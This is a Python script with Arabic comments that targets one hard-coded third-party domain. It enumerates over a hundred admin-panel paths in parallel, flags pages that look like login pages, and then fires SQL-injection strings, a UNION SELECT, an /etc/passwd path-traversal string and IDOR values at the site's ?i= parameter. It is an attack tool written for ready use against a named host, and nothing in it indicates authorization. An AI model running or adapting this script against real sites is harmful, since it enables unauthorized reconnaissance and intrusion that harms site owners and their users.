#!/usr/bin/env python3
# admin_finder.py — كشف مسارات لوحة الإدارة واختبار ?i=
import sys, socket, urllib.request, urllib.error
from concurrent.futures import ThreadPoolExecutor, as_completed

TARGET = "https://policy-css.xo.je"
PATHS = [
    "/admin","/admin/","/admin/login","/administrator","/administrator/",
    "/manage","/management","/panel","/control","/cp","/admincp","/webadmin",
    "/admin/index.php","/admin/index.html","/login","/auth","/backend","/cms",
    "/wp-admin","/manager","/console","/setup","/install","/phpmyadmin","/pma",
    "/dbadmin","/siteadmin","/user","/users","/account","/accounts","/root",
    "/superadmin","/staff","/moderator","/mod","/operator","/webmaster","/config",
    "/settings","/options","/administration","/admin_area","/admin_panel",
    "/controlpanel","/cp_login","/admin_login","/signin","/sign-in","/member",
    "/members","/client","/clients","/portal","/dash","/dashboard",
    "/admin/dashboard","/admin/home","/admin/main","/admin/console",
    "/admin/control","/admin/manage","/admin/system","/admin/settings",
    "/admin/config","/admin/users","/admin/login.php","/admin/login.html",
    "/admin/auth","/admin/signin","/admin/panel","/admin/cp","/admin/webadmin",
    "/admin/backend","/admin/cms","/admin/wp-admin","/admin/manager",
    "/admin/setup","/admin/install","/admin/phpmyadmin","/admin/pma",
    "/admin/dbadmin","/admin/siteadmin","/admin/user","/admin/users",
    "/admin/account","/admin/accounts","/admin/root","/admin/superadmin",
    "/admin/staff","/admin/moderator","/admin/mod","/admin/operator",
    "/admin/webmaster","/admin/config","/admin/settings","/admin/options",
    "/admin/administration","/admin/admin_area","/admin/admin_panel",
    "/admin/controlpanel","/admin/cp_login","/admin/admin_login",
    "/admin/signin","/admin/sign-in","/admin/member","/admin/members",
    "/admin/client","/admin/clients","/admin/portal","/admin/dash",
    "/admin/dashboard"
]
KEYWORDS = [b"login", b"password", b"username", b"admin", b"sign in", b"sign-in", b"dashboard", b"control panel", b"administrator"]

def selftest():
    try:
        socket.gethostbyname("policy-css.xo.je")
        print("[SELFTEST] DNS resolution OK")
    except Exception as e:
        print(f"[SELFTEST] DNS failed: {e}")
    try:
        req = urllib.request.Request(TARGET, headers={"User-Agent": "Mozilla/5.0"})
        with urllib.request.urlopen(req, timeout=8) as r:
            print(f"[SELFTEST] Target reachable: {r.status}")
    except Exception as e:
        print(f"[SELFTEST] Target not reachable directly: {e}")

def check_path(path):
    url = TARGET.rstrip("/") + path
    headers = {"User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36"}
    try:
        req = urllib.request.Request(url, headers=headers)
        with urllib.request.urlopen(req, timeout=10) as resp:
            body = resp.read(2048)
            code = resp.status
    except urllib.error.HTTPError as e:
        code = e.code
        body = e.read(2048) if hasattr(e, 'read') else b""
    except Exception:
        return None
    hits = [k.decode() for k in KEYWORDS if k in body.lower()]
    return {"url": url, "code": code, "len": len(body), "hits": hits}

def test_param_i():
    print("\n[+] اختبار الباراميتر ?i= للتلاعب / IDOR:")
    for val in ["0","2","99999","admin","1' OR 1=1--","1 UNION SELECT 1,2,3--","../../etc/passwd"]:
        url = f"{TARGET}/?i={val}"
        try:
            req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
            with urllib.request.urlopen(req, timeout=10) as resp:
                body = resp.read(512).decode(errors="ignore")
                print(f"    ?i={val} -> {resp.status} | {body[:120].replace(chr(10),' ')}")
        except urllib.error.HTTPError as e:
            print(f"    ?i={val} -> HTTP {e.code}")
        except Exception as e:
            print(f"    ?i={val} -> ERR {e}")

def main():
    if "--selftest" in sys.argv:
        selftest()
        return
    print(f"[+] الهدف: {TARGET}")
    print(f"[+] عدد المسارات: {len(PATHS)}")
    found = []
    with ThreadPoolExecutor(max_workers=20) as ex:
        futures = {ex.submit(check_path, p): p for p in PATHS}
        for fut in as_completed(futures):
            res = fut.result()
            if res and res["code"] in (200, 301, 302, 403, 401):
                tag = "LOGIN?" if res["hits"] else ""
                print(f"[{res['code']}] {res['url']} (len={res['len']}) {tag} {res['hits']}")
                found.append(res)
    test_param_i()
    print(f"\n[+] الانتهاء. المسارات المشبوهة: {len(found)}")

if __name__ == "__main__":
    main()